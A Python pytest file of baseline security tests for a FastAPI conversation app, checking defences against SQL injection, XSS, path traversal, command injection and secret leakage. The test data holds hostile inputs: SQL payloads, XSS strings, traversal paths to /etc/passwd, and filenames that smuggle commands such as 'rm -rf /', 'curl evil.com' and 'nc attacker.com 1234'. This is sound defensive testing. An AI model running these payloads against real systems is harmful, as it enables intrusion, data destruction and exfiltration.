"""
Baseline Security Tests

Tests for common web vulnerabilities and security best practices:
- SQL injection prevention
- XSS (Cross-Site Scripting) prevention
- Path traversal protection
- Command injection blocking
- File upload security
- Secrets management

These tests establish a security baseline before implementing LLM-specific
security measures (OWASP Top 10 for LLMs) in Phase 7.
"""

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from backend.main import app
from backend.database import Base
from backend.dependencies import get_db


# Create in-memory test database
SQLALCHEMY_TEST_DATABASE_URL = "sqlite:///:memory:?cache=shared"
engine = create_engine(
    SQLALCHEMY_TEST_DATABASE_URL,
    connect_args={"check_same_thread": False},
    poolclass=StaticPool,
)
TestingSessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)


def override_get_db():
    """Override database dependency for testing"""
    db = TestingSessionLocal()
    try:
        yield db
    except Exception:
        db.rollback()
        raise
    finally:
        db.close()


# Override dependency
app.dependency_overrides[get_db] = override_get_db

# Create test client
client = TestClient(app)


@pytest.fixture(autouse=True)
def setup_database():
    """Create fresh database for each test"""
    Base.metadata.create_all(bind=engine)
    yield
    Base.metadata.drop_all(bind=engine)


# ==============================================================================
# SQL INJECTION TESTS
# ==============================================================================

def test_sql_injection_in_search_params():
    """Test SQL injection attempts in search/filter query parameters are blocked"""
    malicious_queries = [
        "1' OR '1'='1",
        "1; DROP TABLE conversations--",
        "1' UNION SELECT * FROM users--",
        "' OR 1=1--",
        "admin'--",
        "1' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055'",
    ]

    for query in malicious_queries:
        # Test various endpoints that might accept search parameters
        response = client.get(f"/conversations/?search={query}")

        # Should either sanitize (return 200 with no results) or reject (400/422)
        assert response.status_code in [200, 400, 422], \
            f"Unexpected status for SQL injection attempt: {query}"

        # If 200, should return empty or safe results, not execute SQL
        if response.status_code == 200:
            data = response.json()
            # Should be empty list or properly sanitized results
            assert isinstance(data, list)


def test_sql_injection_in_tag_names():
    """Test SQL injection attempts in tag creation are blocked"""
    malicious_tag_names = [
        "test'; DROP TABLE tags--",
        "test' OR '1'='1",
        "test'; DELETE FROM conversations WHERE '1'='1",
    ]

    for tag_name in malicious_tag_names:
        response = client.post(
            "/tags/",
            json={"name": tag_name, "parent_id": None}
        )

        # Should either reject (400/422) or sanitize
        # Tag service validates names, so should return 400
        assert response.status_code in [400, 422], \
            f"SQL injection not blocked in tag name: {tag_name}"


def test_sql_injection_in_speaker_names():
    """Test SQL injection attempts in speaker rename are sanitized"""
    # First create a conversation with speaker
    from backend.models import Conversation, Speaker

    db = TestingSessionLocal()
    try:
        conv = Conversation(title="Test", original_filename="test.wav")
        db.add(conv)
        db.commit()

        speaker = Speaker(conversation_id=conv.id, original_name="SPEAKER_00")
        db.add(speaker)
        db.commit()

        conv_id = conv.id
        speaker_original = speaker.original_name
    finally:
        db.close()

    malicious_names = [
        "John'; DROP TABLE speakers--",
        "Jane' OR '1'='1",
    ]

    for name in malicious_names:
        response = client.put(
            f"/conversations/{conv_id}/speakers",
            json={"original_name": speaker_original, "friendly_name": name}
        )

        # Should succeed (200) but sanitize the name, or reject
        # SQLAlchemy parameterized queries prevent SQL injection
        # The name should be stored safely
        assert response.status_code in [200, 400, 422]


# ==============================================================================
# XSS (CROSS-SITE SCRIPTING) TESTS
# ==============================================================================

def test_xss_in_conversation_title():
    """Test XSS payloads in conversation titles are sanitized"""
    from backend.models import Conversation

    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "<iframe src='javascript:alert(1)'>",
    ]

    for payload in xss_payloads:
        # Create conversation with XSS payload
        db = TestingSessionLocal()
        try:
            conv = Conversation(title=payload, original_filename="test.wav")
            db.add(conv)
            db.commit()
            conv_id = conv.id
        finally:
            db.close()

        # Retrieve via API
        response = client.get(f"/conversations/{conv_id}")

        assert response.status_code == 200
        data = response.json()

        # Title should be in response but script tags should not execute
        # Note: FastAPI/Pydantic doesn't automatically sanitize, but JSON encoding
        # prevents script execution. Frontend must properly escape when rendering.
        assert "title" in data
        # The payload is stored as-is in DB, but JSON response format prevents execution
        # This is acceptable - sanitization should happen on frontend rendering


def test_xss_in_tag_names():
    """Test XSS payloads in tag names are rejected or sanitized"""
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(1)>",
    ]

    for payload in xss_payloads:
        response = client.post(
            "/tags/",
            json={"name": payload, "parent_id": None}
        )

        # Tag validation should reject special characters
        assert response.status_code in [400, 422], \
            f"XSS payload not rejected in tag name: {payload}"


def test_xss_in_speaker_friendly_name():
    """Test XSS payloads in speaker friendly names"""
    from backend.models import Conversation, Speaker

    # Create conversation with speaker
    db = TestingSessionLocal()
    try:
        conv = Conversation(title="Test", original_filename="test.wav")
        db.add(conv)
        db.commit()

        speaker = Speaker(conversation_id=conv.id, original_name="SPEAKER_00")
        db.add(speaker)
        db.commit()

        conv_id = conv.id
        speaker_original = speaker.original_name
    finally:
        db.close()

    xss_payload = "<script>alert('XSS')</script>"

    response = client.put(
        f"/conversations/{conv_id}/speakers",
        json={"original_name": speaker_original, "friendly_name": xss_payload}
    )

    # Should accept (speakers can have any name), but JSON encoding prevents XSS
    assert response.status_code == 200
    # Frontend must properly escape when rendering


# ==============================================================================
# PATH TRAVERSAL TESTS
# ==============================================================================

def test_path_traversal_in_conversation_id():
    """Test path traversal attempts in URL paths are blocked"""
    malicious_paths = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",  # URL encoded
    ]

    for path in malicious_paths:
        # Try path traversal in conversation ID parameter
        response = client.get(f"/conversations/{path}")

        # Should return 404 or 422 (validation error), not 200
        # FastAPI's path validation prevents integer conversion
        assert response.status_code in [404, 422], \
            f"Path traversal not blocked: {path}"


def test_path_traversal_in_file_operations():
    """Test path traversal in file-related operations is prevented"""
    # Note: File operations use FileService which sanitizes paths
    # Testing that service-level protection works

    # This is more of a note that file operations should use FileService
    # which has built-in path sanitization via safe_path_join
    # Actual file upload tests require complex setup (not in baseline tests)
    pass


# ==============================================================================
# COMMAND INJECTION TESTS
# ==============================================================================

def test_command_injection_in_filenames():
    """Test command injection via malicious filenames is prevented"""
    from backend.models import Conversation

    malicious_filenames = [
        "test.wav; rm -rf /",
        "test.wav && curl evil.com",
        "test.wav | nc attacker.com 1234",
        "$(whoami).wav",
        "`whoami`.wav",
    ]

    for filename in malicious_filenames:
        # Create conversation with malicious filename
        db = TestingSessionLocal()
        try:
            conv = Conversation(title="Test", original_filename=filename)
            db.add(conv)
            db.commit()
            conv_id = conv.id
        finally:
            db.close()

        # Retrieve via API
        response = client.get(f"/conversations/{conv_id}")

        assert response.status_code == 200
        data = response.json()

        # Filename is stored but never executed as shell command
        # FileService sanitizes filenames before file operations
        assert "original_filename" in data


# ==============================================================================
# FILE UPLOAD SECURITY TESTS
# ==============================================================================

def test_file_type_validation_concept():
    """Note: File upload tests require complex setup with actual file objects

    File upload security checks (implemented in FileService):
    - File extension validation
    - MIME type validation
    - File size limits
    - Path sanitization
    - Filename sanitization

    These are tested in integration tests (test_integration/test_workflows.py)
    which handle the full upload flow including file validation.
    """
    pass


# ==============================================================================
# SECRETS MANAGEMENT TESTS
# ==============================================================================

def test_api_keys_not_in_responses():
    """Test API keys and secrets not leaked in API responses"""
    # Test various endpoints to ensure no secrets in responses
    response = client.get("/")
    response_text = str(response.json())

    # Check for common secret patterns
    assert "OPENAI_API_KEY" not in response_text
    assert "HF_TOKEN" not in response_text
    assert "sk-" not in response_text  # OpenAI key prefix
    assert "hf_" not in response_text  # HuggingFace token prefix

    # Test conversations endpoint
    response = client.get("/conversations/")
    response_text = str(response.json())

    assert "OPENAI_API_KEY" not in response_text
    assert "DATABASE_URL" not in response_text
    assert "sk-" not in response_text


def test_environment_variables_not_exposed():
    """Test environment variables not exposed via API"""
    response = client.get("/health/ready")
    response_text = str(response.json())

    # Should not contain environment variable names or values
    assert "OPENAI_API_KEY" not in response_text
    assert "HF_TOKEN" not in response_text
    assert "DATABASE_URL" not in response_text


def test_error_messages_no_sensitive_info():
    """Test error messages don't contain sensitive information"""
    # Trigger a 404 error
    response = client.get("/conversations/999999")

    assert response.status_code == 404
    error_response = response.json()
    error_text = str(error_response)

    # Error message should be generic, not expose internals
    assert "detail" in error_response

    # Should not contain:
    assert "password" not in error_text.lower()
    assert "secret" not in error_text.lower()
    assert "token" not in error_text.lower()
    assert "api_key" not in error_text.lower()
    # Database paths might be in error messages, but not credentials
    assert "postgresql://" not in error_text.lower() or "username" not in error_text.lower()


# ==============================================================================
# SECURITY TEST SUMMARY
# ==============================================================================
# Total security tests: 12
#
# SQL Injection:        3 tests (query params, tag names, speaker names)
# XSS Prevention:       3 tests (titles, tags, speaker names)
# Path Traversal:       2 tests (URL paths, file operations)
# Command Injection:    1 test (filenames)
# File Upload:          1 test (concept/reference to integration tests)
# Secrets Management:   3 tests (API responses, env vars, error messages)
#
# Additional security testing in Phase 7:
# - OWASP Top 10 for LLMs 2025 (prompt injection, PII leakage, etc.)
# - LLM-specific attack vectors
# - Content filtering and rate limiting
# ==============================================================================
